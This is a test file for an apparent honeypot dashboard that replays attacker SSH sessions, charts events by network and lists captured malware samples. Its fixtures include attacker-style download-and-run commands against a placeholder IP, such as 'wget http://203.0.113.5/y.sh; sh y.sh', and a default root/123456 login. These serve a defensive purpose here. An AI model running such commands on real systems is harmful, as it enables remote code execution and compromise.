import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { act, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import Transcript from "../components/figures/Transcript";
import NetworkStrip from "../components/figures/NetworkStrip";
import FileSquares from "../components/figures/FileSquares";
import YearChart from "../components/figures/YearChart";
import PickProvider from "../components/PickProvider";
import EventList from "../components/EventList";
import DataTable from "../components/ui/DataTable";
import { transcriptOf } from "../lib/transcript";
import { opening } from "../lib/nav";
import { fileKind } from "../lib/fileKind";

const at = (seconds) => new Date(Date.UTC(2026, 11, 20, 9, 0, 0) + seconds * 1000).toISOString();
const event = (seconds, fields = {}) => ({ timestamp: at(seconds), command: null, username: null, password: null, tags: [], ...fields });

const VISIT = [
  event(0),
  event(4, { username: "root", password: "123456" }),
  event(8, { command: "wget http://203.0.113.5/y.sh; sh y.sh", tags: ["T1105"] }),
  event(18, { command: "exit" }),
];

const realMatchMedia = window.matchMedia;
const withMedia = (pattern) => {
  window.matchMedia = (query) => ({ ...realMatchMedia(query), matches: query.includes(pattern) });
};
afterEach(() => {
  window.matchMedia = realMatchMedia;
  vi.useRealTimers();
});

describe("transcriptOf", () => {
  it("tells the login that worked from the ones that did not", () => {
    const { steps, duration } = transcriptOf([
      event(0),
      event(1, { username: "root", password: "a" }),
      event(2, { username: "root", password: "b" }),
      event(3, { command: "id" }),
    ]);
    expect(steps.map((s) => s.kind)).toEqual(["connection", "login", "login", "command"]);
    expect(steps.map((s) => s.worked)).toEqual([undefined, false, true, undefined]);
    expect(duration).toBe(3000);
  });

  it("gives a one-liner a row per step, each explained", () => {
    const [, , fetch] = transcriptOf(VISIT).steps;
    expect(fetch.rows.map((r) => r.note)).toEqual(["Downloads y.sh from 203.0.113.5", "Runs the downloaded file y.sh"]);
  });

  it("folds what is a file and what might as well be", () => {
    const script = transcriptOf([event(0, { command: "#!/bin/sh\nwget http://203.0.113.5/a\n" })]).steps[0];
    expect(script).toMatchObject({ kind: "script", unit: "lines" });
    const long = Array.from({ length: 12 }, (_, i) => `echo ${i}`).join("; ");
    expect(transcriptOf([event(0, { command: long })]).steps[0]).toMatchObject({ kind: "script", unit: "steps" });
    expect(transcriptOf([event(0, { command: "id; uname" })]).steps[0].kind).toBe("command");
  });

  it("shortens a pasted binary and keeps the rest of the step", () => {
    const blob = "A".repeat(4000);
    const [row] = transcriptOf([event(0, { command: `echo ${blob} > /tmp/x` })]).steps[0].rows;
    expect(row.text.length).toBeLessThan(200);
    expect(row.omitted).toBeGreaterThan(3900);
    expect(row.text).toContain("/tmp/x");
  });

  it("survives nothing, and events without tags", () => {
    expect(transcriptOf([])).toEqual({ steps: [], duration: 0 });
    expect(transcriptOf(undefined).steps).toEqual([]);
    expect(transcriptOf([{ timestamp: at(0), command: "id" }]).steps[0].tags).toEqual([]);
  });
});

describe("Transcript", () => {
  it("stops where it is when paused", () => {
    const { container } = render(<Transcript id="paused" events={VISIT} autoPlay />);
    fireEvent.click(screen.getByRole("button", { name: "Pause" }));
    expect(screen.getByRole("button", { name: "Play" })).toBeInTheDocument();
    const track = container.querySelector('[style*="--at"]');
    expect(Number(track.style.getPropertyValue("--at"))).toBeLessThan(0.5);
    expect(track).toHaveTextContent(/^0\.\d of/);
  });

  it("has every step on the page before it has happened", () => {
    render(<Transcript id="all-there" events={VISIT} autoPlay heading={<h2>One visit</h2>} />);
    expect(screen.getByText("Gets in with this login")).toBeInTheDocument();
    expect(screen.getByText("Runs the downloaded file y.sh")).toBeInTheDocument();
    expect(screen.getByText("exit")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Pause" })).toBeInTheDocument();
  });

  it("plays once per page load, and only on request after that", () => {
    const { unmount } = render(<Transcript id="twice" events={VISIT} autoPlay />);
    unmount();
    render(<Transcript id="twice" events={VISIT} autoPlay />);
    expect(screen.getByRole("button", { name: "Replay" })).toBeInTheDocument();
  });

  it("does not play for someone who asked for less motion", () => {
    withMedia("prefers-reduced-motion");
    render(<Transcript id="still" events={VISIT} autoPlay />);
    expect(screen.getByRole("button", { name: "Replay" })).toBeInTheDocument();
  });

  it("lights steps up as the clock reaches them", () => {
    render(<Transcript id="dots" events={VISIT} />);
    const step = () => screen.getByText("exit").parentElement;
    const quiet = () => step().className.split(" ").includes("text-fg-subtle");
    expect(quiet()).toBe(false);
    fireEvent.click(screen.getByRole("button", { name: "Go to 4.0 s" }));
    expect(quiet()).toBe(true);
    fireEvent.click(screen.getByRole("button", { name: "Go to 18.0 s" }));
    expect(quiet()).toBe(false);
  });

  it("has no clock for a visit that is over before it can be watched", () => {
    render(<Transcript id="short" events={[event(0), event(0.4, { command: "id" })]} />);
    expect(screen.queryByRole("button", { name: /play/i })).toBeNull();
    expect(screen.getByText("id")).toBeInTheDocument();
  });

  it("shows a long visit a part at a time", () => {
    const many = Array.from({ length: 60 }, (_, i) => event(i, { command: `cat /file${i}` }));
    render(<Transcript id="long" events={many} limit={20} />);
    expect(screen.queryByText("cat /file30")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Show 40 more of 60 steps" }));
    expect(screen.getByText("cat /file59")).toBeInTheDocument();
  });

  it("unfolds a script in place, numbered", () => {
    const script = `#!/bin/sh\n${Array.from({ length: 20 }, (_, i) => `X${i}=1`).join("\n")}\nwget http://203.0.113.5/a.sh\n`;
    render(<Transcript id="script" events={[event(0, { command: script })]} />);
    expect(screen.getByText("Downloads a.sh from 203.0.113.5")).toBeInTheDocument();
    expect(screen.queryByText("X3=1")).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Show all 22 lines" }));
    expect(screen.getByText("X3=1")).toBeInTheDocument();
  });

  it("names techniques in words first", () => {
    render(<Transcript id="tech" events={VISIT} techniques />);
    const link = screen.getByRole("link", { name: "Brings in tools from elsewhere" });
    expect(link).toHaveAttribute("href", "/?view=inside&tag=T1105#techniques");
    expect(link.parentElement).toHaveTextContent("Brings in tools from elsewhere T1105");
  });
});

describe("NetworkStrip", () => {
  const concentration = { events: 100, networks: 40, thresholds: [{ share: 0.5, networks: 2 }] };
  const networks = [
    { asn: 1, org: "DIGITALOCEAN-ASN", total: "30", unique_ips: "4" },
    { asn: 2, org: "Second", total: "25", unique_ips: "3" },
    { asn: 3, org: "Third", total: "5", unique_ips: "2" },
  ];
  beforeEach(() => window.history.replaceState(null, "", "/"));

  it("says what half of everything came from, and names the largest", () => {
    render(<PickProvider><NetworkStrip concentration={concentration} networks={networks} /></PickProvider>);
    expect(screen.getByRole("img")).toHaveAccessibleName(
      "Events by network. 2 of 40 networks caused half of them, DigitalOcean the most."
    );
    expect(screen.getByText("the other 38")).toBeInTheDocument();
  });

  it("does not call half what it cannot draw", () => {
    render(<PickProvider><NetworkStrip concentration={concentration} networks={networks.slice(0, 1)} /></PickProvider>);
    expect(screen.queryByText(/half of all events/)).toBeNull();
  });

  it("follows a network when it is pressed, and lets go when pressed again", () => {
    render(<PickProvider><NetworkStrip concentration={concentration} networks={networks} /></PickProvider>);
    const link = screen.getByRole("link", { name: "DigitalOcean" });
    fireEvent.click(link);
    expect(window.location.search).toBe("?pick=asn%3A1");
    expect(screen.getByText(/30 events from 4 addresses, 30.0% of/)).toBeInTheDocument();
  });

  it("draws nothing it has not got", () => {
    const { container } = render(<PickProvider><NetworkStrip concentration={null} networks={[]} /></PickProvider>);
    expect(container.textContent).toBe("");
  });
});

describe("FileSquares", () => {
  const files = [
    { sha256: "a".repeat(64), first_seen: "2025-12-30T10:00:00Z", vt_found: true, vt_malicious: 40, vt_undetected: 24, vt_type: "ELF", vt_magic: "ELF 64-bit LSB executable, x86-64" },
    { sha256: "b".repeat(64), first_seen: "2026-02-01T10:00:00Z", vt_found: false },
    { sha256: "c".repeat(64), first_seen: null },
  ];

  it("has a square per dated file and a column per month, the empty ones too", () => {
    const { container } = render(<FileSquares files={files}>Each square is one file.</FileSquares>);
    expect(container.querySelectorAll("[data-sha]")).toHaveLength(2);
    expect(screen.getByText(/Dec 2025/)).toBeInTheDocument();
    expect(screen.getByText(/Jan 2026/)).toBeInTheDocument();
    expect(screen.getByText("Each square is one file.")).toBeInTheDocument();
  });

  it("reads out the selected file and reports a click", () => {
    const onSelect = vi.fn();
    const { container } = render(<FileSquares files={files} selected={files[0].sha256} onSelect={onSelect} />);
    expect(screen.getByText(/Linux program, 64-bit PC\. Flagged as malware by 40 of 64/)).toBeInTheDocument();
    fireEvent.click(container.querySelectorAll("[data-sha]")[1]);
    expect(onSelect).toHaveBeenCalledWith(files[1]);
  });

  it("puts what VirusTotal says about a type in words", () => {
    expect(fileKind({ vt_magic: "ELF 32-bit LSB executable, ARM, EABI4 version 1 (SYSV)" })).toBe("Linux program, 32-bit ARM");
    expect(fileKind({ vt_type: "Shell script", vt_magic: "POSIX shell script" })).toBe("Shell script");
    expect(fileKind({ vt_found: false })).toBe("Unknown");
  });
});

describe("YearChart", () => {
  it("draws weeks where days would be too thin, and still moves by days", () => {
    const days = Array.from({ length: 400 }, (_, i) => ({
      day: new Date(Date.UTC(2025, 10, 24) + i * 86_400_000).toISOString().slice(0, 10),
      state: "counted", events: 100, uniqueIps: 1,
    }));
    const width = vi.spyOn(HTMLElement.prototype, "clientWidth", "get").mockReturnValue(390);
    const onSelect = vi.fn();
    const { container } = render(<YearChart days={days} selected={days[10].day} onSelect={onSelect} />);
    expect(container.querySelector('[data-series="days"]').getAttribute("d").match(/z/g).length).toBe(Math.ceil(400 / 7));
    fireEvent.keyDown(screen.getByRole("slider"), { key: "ArrowRight" });
    expect(onSelect).toHaveBeenCalledWith(days[11].day);
    width.mockRestore();
  });

  it("holds its height with nothing to draw", () => {
    const { container } = render(<YearChart days={[]} height={200} />);
    expect(container.firstChild).toHaveStyle({ height: "200px" });
  });
});

describe("EventList", () => {
  const rows = [
    { timestamp: at(10), src_ip: "3.3.3.3", dest_port: 22, username: null, password: null, command: "wget http://x/y.sh", session_id: "c", country_iso: "CN" },
    { timestamp: at(5), src_ip: "2.2.2.2", dest_port: 22, username: "root", password: "123456", command: null, session_id: "b", country_iso: "CN" },
    { timestamp: at(0), src_ip: "1.1.1.1", dest_port: 22, username: null, password: null, command: null, session_id: "a", country_iso: "CN" },
  ];
  const api = { rows, loading: false, error: "", refetch: vi.fn() };
  beforeEach(() => window.history.replaceState(null, "", "/"));

  it("opens a row's visit from a real link, and from anywhere in the row", () => {
    render(<EventList api={api} />);
    const link = screen.getByRole("link", { name: /^Visit from 3\.3\.3\.3/ });
    expect(link).toHaveAttribute("href", "/?ip=3.3.3.3&session=c");
    fireEvent.click(screen.getByText("wget http://x/y.sh"));
    expect(window.location.search).toBe("?ip=3.3.3.3&session=c");
  });

  it("leaves an address in a row to answer for itself", () => {
    render(<EventList api={api} />);
    fireEvent.click(screen.getByRole("link", { name: "2.2.2.2" }));
    expect(window.location.search).toBe("?ip=2.2.2.2");
  });

  it("filters by kind, in the address", () => {
    render(<EventList api={api} />);
    fireEvent.click(screen.getByRole("button", { name: "Logins" }));
    expect(screen.getByText("root / 123456")).toBeInTheDocument();
    expect(screen.queryByText("wget http://x/y.sh")).toBeNull();
    expect(window.location.search).toBe("?kind=login");
  });

  it("tells a failure from an empty feed, and offers to try again", () => {
    const { rerender } = render(<EventList api={{ ...api, rows: [] }} />);
    expect(screen.getByText("No events yet.")).toBeInTheDocument();
    rerender(<EventList api={{ ...api, rows: [], error: "API error 502" }} />);
    fireEvent.click(screen.getByRole("button", { name: "Try again" }));
    expect(api.refetch).toHaveBeenCalled();
  });
});

describe("DataTable", () => {
  const columns = [
    { key: "name", header: "Name", opens: true, phone: "title" },
    { key: "place", header: "Place", phone: "line" },
    { key: "n", header: "Tries", align: "right", phone: "aside", phoneRender: (r) => `${r.n} tries` },
    { key: "id", header: "Id", phone: "hide" },
  ];
  const rows = [{ name: "one", place: "Oslo", n: 3, id: "x1" }];

  it("puts a phone's row on a few lines without its headers", () => {
    withMedia("max-width");
    const { container } = render(<DataTable label="Things" columns={columns} rows={rows} />);
    expect(container.querySelector("table")).toBeNull();
    const item = within(screen.getByRole("list", { name: "Things" })).getByRole("listitem");
    expect(item).toHaveTextContent("oneOslo3 tries");
    expect(item).not.toHaveTextContent("x1");
  });

  it("gives an openable row a named link on a phone too", () => {
    withMedia("max-width");
    render(<DataTable columns={columns} rows={rows} open={(r) => opening({ file: r.id }, { label: `Open ${r.name}` })} />);
    expect(screen.getByRole("link", { name: "Open one" })).toHaveAttribute("href", expect.stringContaining("file=x1"));
  });

  it("holds the height of the rows to come", () => {
    const { container } = render(<DataTable columns={columns} rows={[]} loading skeletonRows={25} />);
    expect(container.querySelectorAll('[aria-busy="true"] > div')).toHaveLength(25);
  });

  it("puts a detail line under its row", () => {
    render(<DataTable columns={columns} rows={rows} renderDetail={(r) => <p>more about {r.name}</p>} />);
    expect(screen.getByText("more about one").closest("td")).toHaveAttribute("colspan", "4");
  });
});

describe("a script that is one of the captured files", () => {
  const script = "#!/bin/sh\nid\n";
  afterEach(() => vi.restoreAllMocks());

  it("is said to be one on an exact match only", async () => {
    const sha = [...new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(script)))]
      .map((b) => b.toString(16).padStart(2, "0")).join("");
    global.fetch = vi.fn(async () => ({ ok: true, json: async () => ({ rows: [{ sha256: sha, vt_found: false }] }) }));
    render(<Transcript id="match" events={[event(0, { command: script })]} />);
    expect(await screen.findByRole("link", { name: "captured files" })).toHaveAttribute("href", `/?view=left&file=${sha}#files`);

    global.fetch = vi.fn(async () => ({ ok: true, json: async () => ({ rows: [{ sha256: "f".repeat(64) }] }) }));
    await act(async () => {
      render(<Transcript id="no-match" events={[event(0, { command: `${script}#` })]} />);
    });
    await waitFor(() => expect(global.fetch).toHaveBeenCalled());
    expect(screen.getAllByRole("link", { name: "captured files" })).toHaveLength(1);
  });
});
